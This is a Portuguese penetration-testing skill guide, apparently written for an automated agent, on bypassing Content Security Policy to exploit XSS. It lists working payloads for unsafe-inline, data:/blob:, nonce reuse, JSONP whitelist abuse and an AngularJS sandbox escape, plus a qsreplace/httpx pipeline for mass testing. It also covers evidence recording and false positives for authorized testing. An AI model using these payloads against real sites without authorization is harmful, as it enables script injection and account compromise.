---
title: XSS — Bypass de CSP
tags: [xss, csp, bypass, nonce, unsafe-inline, unsafe-eval, jsonp, whitelist]
upstream: xss-skills-material/CSP Bypass em XSS.md, CSP Bypass (Inline & Eval).md, CSP Bypass (Nonce).md, CSP Bypass via Exploração de Whitelists de JSONP.md
---

# XSS — bypass de CSP

> CSP não corrige XSS: ela limita o dano. Se você tem injeção e o CSP é fraco,
> o XSS continua explorável. Leia a política **antes** de concluir que o
> payload "não funcionou".

## Quando usar

- Existe reflexão/injeção confirmada, mas scripts não executam.
- A resposta traz `Content-Security-Policy` (ou `-Report-Only`).
- Você quer avaliar se o CSP é real ou decorativo.

## 1. Ler a política

```bash
curl -skI "https://ALVO/" | grep -i "content-security-policy"
```

Liste as diretivas relevantes: `script-src`, `default-src`, `object-src`,
`base-uri`, `form-action`, `connect-src`, `img-src`, `frame-ancestors`.

Lembretes:

- `default-src` é o fallback das diretivas **ausentes**.
- `form-action` e `base-uri` **não** herdam de `default-src`.
- `script-src 'none'` bloqueia scripts, mas não bloqueia injeção de HTML.

## 2. Casos que anulam a proteção

| Política | Bypass |
|---|---|
| `script-src 'unsafe-inline'` | `<script>`, `onerror`, `javascript:` diretos |
| `script-src 'unsafe-eval'` | gadgets DOM (`eval`, `setTimeout("...")`, `new Function`) |
| `script-src data:` | `<script src="data:text/javascript,alert(93471)">` |
| `script-src *` / ausente | XSS clássico |
| whitelist de CDN | hospedar JS em domínio permitido ou usar JSONP |
| nonce estático/previsível | reutilizar o nonce |
| `base-uri` ausente | injeção de `<base>` (ver `xss-dangling-markup-e-base`) |

### `unsafe-inline`

```html
<script>alert(93471)</script>
<img src=x onerror=alert(93471)>
<svg onload=alert(93471)>
<a href="javascript:alert(93471)">x</a>
```

### `data:` / `blob:`

```html
<script src="data:text/javascript,alert(93471)"></script>
```

```html
<script>
var b=new Blob(["alert(93471)"],{type:"application/javascript"});
var s=document.createElement("script");s.src=URL.createObjectURL(b);document.body.appendChild(s);
</script>
```

### `unsafe-eval` + gadget

`unsafe-eval` sozinho não injeta tag; ele permite que **sinks DOM** avaliem
texto. Procure sinks que recebem seu input: `eval`, `setTimeout(string)`,
`setInterval(string)`, `new Function`, `$.globalEval` (jQuery antigo).

## 3. Nonce

Teste em duas requisições: o nonce muda?

```bash
for i in 1 2 3; do curl -sk "https://ALVO/" | grep -o 'nonce="[^"]*"' | head -1; done
```

| Resultado | Consequência |
|---|---|
| Mesmo valor sempre | nonce estático → reuse: `<script nonce="VALOR">alert(93471)</script>` |
| Sequencial/previsível | tente prever; registre a fraqueza |
| Aleatório e forte | não dá para reutilizar; tente roubá-lo |

Roubo de nonce via **dangling markup**: se você tem injeção de HTML *antes* de um
`<script nonce="...">` legítimo, deixe um atributo aberto para capturar o valor
(ver `xss-dangling-markup-e-base`).

Injeção de política: se a aplicação reflete input no **header** CSP, você pode
sobrescrever a política (`script-src 'unsafe-inline'`). Isso é header injection,
não XSS.

## 4. Whitelist de domínio

Se o CSP permite um domínio, o script vem dele e executa. Duas rotas:

**JSONP**: procure endpoints com `?callback=` no domínio permitido.

```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(93471)"></script>
```

Base de endpoints: JSONBee (`https://github.com/zigoo0/JSONBee`). Automatize:

```bash
cat urls.txt | qsreplace '"><script src="https://DOMINIO-PERMITIDO/endpoint?callback=alert(93471)"></script>' \
  | httpx -silent -match-string "alert(93471)" -status-code
```

**AngularJS** (se o domínio permitido hospeda Angular):

```html
<div ng-app>{{constructor.constructor('alert(93471)')()}}</div>
```

**CDN com upload público**: se o domínio permitido aceita upload de arquivos,
hospede `payload.js` nele.

## 5. `strict-dynamic` e hashes

- `'strict-dynamic'` faz o navegador ignorar whitelists e confiar só em scripts
  carregados por script confiável. Se o CSP usa `strict-dynamic` + nonce forte,
  não há bypass prático por whitelist.
- Hashes (`'sha256-...'`) só permitem o script exato; não reutilizável.

Nesses casos, registre a limitação: CSP forte + injeção de HTML sem script =
impacto limitado (dangling markup ainda pode vazar dados).

## Evidência mínima (`record_finding`)

- `evidence`: header CSP literal + payload + explicação de qual diretiva permite.
- `control_evidence`: o mesmo payload sem o bypass (bloqueado), se possível.
- Não registre "CSP bypass" sem uma rota concreta: `unsafe-inline` declarado,
  JSONP refletindo o callback, nonce estático, etc.

## Cobertura (`record_coverage`)

- `csp-header` — política lida e classificada.
- `csp-inline` / `csp-eval` / `csp-nonce` / `csp-whitelist` — qual rota testada.
- `csp-base-uri` — `base-uri` ausente?

## Falsos positivos e kill signals

- `Content-Security-Policy-Report-Only` **não bloqueia** nada: se só há
  report-only, o XSS executa normalmente (não é "bypass", é ausência de CSP).
- CSP com `nonce` forte e `strict-dynamic` + sem `base-uri`: sem bypass por
  whitelist; não force a barra.
- Reflexo em `script-src` sem conseguir injetar `;` (não quebra a diretiva).
- Política com `'unsafe-inline'` mas **sem** injeção de HTML: não há achado.

## Orçamento e parada

- Ler o header é 1 requisição; classificar leva minutos.
- Teste a rota mais provável (inline → eval → nonce → whitelist) e pare quando
  confirmar ou esgotar as plausíveis.
